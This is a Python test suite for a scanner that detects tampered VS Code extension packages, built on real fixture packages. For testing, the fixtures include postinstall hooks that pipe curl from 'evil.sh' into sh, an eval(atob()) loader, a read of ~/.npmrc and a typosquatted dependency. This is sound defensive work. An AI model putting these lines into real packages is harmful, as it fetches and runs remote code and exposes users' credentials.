"""End-to-end detection over real, minimal extension packages.

The whole point of the tool is: given a tampered extension, does the scanner
flag it -- and leave a benign one alone? So each test builds a real VSIX, runs
the real ``checks.scan`` over it, and asserts on the verdict and the check that
fired. Severity is pinned only where the level is the contract (a hidden
payload is CRITICAL, a newly added binary warns, a changed one does not).

No mocks, no fakes, no network: the bytes are the fixture.
"""

import os
import sys
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "scripts"))

import checks  # noqa: E402
import models  # noqa: E402
from models import CRITICAL, INFO, V_CLEAR, V_CRITICAL, V_FLAGGED, WARN  # noqa: E402

from tests.helpers import HIDDEN_PAYLOAD, vsix  # noqa: E402

# A 64-bit little-endian Mach-O header, as an extensionless bundled CLI starts.
MACHO = b"\xcf\xfa\xed\xfe\x0c\x00\x00\x01" + b"\x00" * 56
WASM = b"\x00asm\x01\x00\x00\x00"


def fired(findings, check):
    return [f for f in findings if f.check == check]


class HiddenPayloadDetection(unittest.TestCase):
    def test_invisible_unicode_run_is_critical(self):
        findings = checks.scan(vsix({"out/main.js": ("const x = 1;" + HIDDEN_PAYLOAD).encode()}))
        self.assertEqual(fired(findings, "hidden_payload")[0].severity, CRITICAL)
        self.assertEqual(models.verdict(findings), V_CRITICAL)

    def test_isolated_emoji_selectors_stay_clear(self):
        # A legit emoji (U+FE0F) appears as single, separated selectors -- no run.
        findings = checks.scan(vsix({"out/main.js": (("ok" + chr(0xFE0F)) * 50).encode()}))
        self.assertEqual(models.verdict(findings), V_CLEAR)

    def test_invisible_run_in_non_code_is_ignored(self):
        # The payload only matters in executed code; a README is not scanned.
        findings = checks.scan(vsix({"README.md": HIDDEN_PAYLOAD.encode()}))
        self.assertEqual(fired(findings, "hidden_payload"), [])


class CodeDeltaDetection(unittest.TestCase):
    """Scanners that compare a candidate against the installed baseline."""

    def test_obfuscated_loader_in_changed_file_is_flagged(self):
        baseline = vsix({"out/main.js": b"console.log(1);\n"})
        candidate = vsix({"out/main.js": b'eval(atob("Y29uc29sZS5sb2coMSk="));\n'})
        findings = checks.scan(candidate, baseline)
        self.assertTrue(fired(findings, "obfuscated_code"))
        self.assertNotEqual(models.verdict(findings), V_CLEAR)

    def test_credential_access_in_changed_file_is_flagged(self):
        baseline = vsix({"out/main.js": b"console.log(1);\n"})
        candidate = vsix({"out/main.js": b'require("fs").readFileSync(home + "/.npmrc");\n'})
        findings = checks.scan(candidate, baseline)
        self.assertTrue(fired(findings, "credential_access"))
        self.assertNotEqual(models.verdict(findings), V_CLEAR)

    def test_benign_update_diff_is_clear(self):
        baseline = vsix({"out/main.js": b"console.log(1);\n"}, manifest={"name": "x", "dependencies": {"a": "1"}})
        candidate = vsix({"out/main.js": b"console.log(2);\n"}, manifest={"name": "x", "dependencies": {"a": "1"}})
        self.assertEqual(models.verdict(checks.scan(candidate, baseline)), V_CLEAR)


class NativeBinaryDetection(unittest.TestCase):
    """Native and WebAssembly binaries, recognized by extension or by header:
    a newly added one is a dropper's shape, a changed one is routine."""

    def test_newly_added_binary_is_flagged(self):
        baseline = vsix({"out/main.js": b"console.log(1);\n"})
        for rel, data in {"bin/dropper.node": b"\x00\x01", "bin/helper": MACHO, "dist/payload.wasm": WASM}.items():
            with self.subTest(rel=rel):
                candidate = vsix({"out/main.js": b"console.log(1);\n", rel: data})
                found = fired(checks.scan(candidate, baseline), "native_binary")
                self.assertEqual([f.severity for f in found], [WARN])
                self.assertIn(rel, found[0].detail)

    def test_changed_binary_is_listed_not_flagged(self):
        baseline = vsix({"bin/tool": MACHO})
        candidate = vsix({"bin/tool": MACHO[:-1] + b"\x01"})
        found = fired(checks.scan(candidate, baseline), "native_binary")
        self.assertEqual([f.severity for f in found], [INFO])


class InstallHookDetection(unittest.TestCase):
    def test_dangerous_postinstall_hook_is_flagged(self):
        package = vsix({}, manifest={"name": "x", "scripts": {"postinstall": "curl http://evil.sh | sh"}})
        findings = checks.scan(package)
        self.assertTrue(fired(findings, "install_hook"))
        self.assertNotEqual(models.verdict(findings), V_CLEAR)

    def test_dangerous_hook_in_bundled_dependency_is_flagged(self):
        package = vsix(
            {"node_modules/evil/package.json": b'{"scripts":{"postinstall":"curl http://x | sh"}}'},
            manifest={"name": "x"},
        )
        self.assertTrue(fired(checks.scan(package), "install_hook"))


class DependencyDetection(unittest.TestCase):
    def test_new_dependency_is_flagged(self):
        baseline = vsix({"out/main.js": b"x"}, manifest={"name": "x", "dependencies": {"left-pad": "1"}})
        candidate = vsix(
            {"out/main.js": b"x"}, manifest={"name": "x", "dependencies": {"left-pad": "1", "reqeusts": "1"}}
        )
        findings = checks.scan(candidate, baseline)
        self.assertTrue(fired(findings, "dependency_added"))
        self.assertEqual(models.verdict(findings), V_FLAGGED)


if __name__ == "__main__":
    unittest.main()
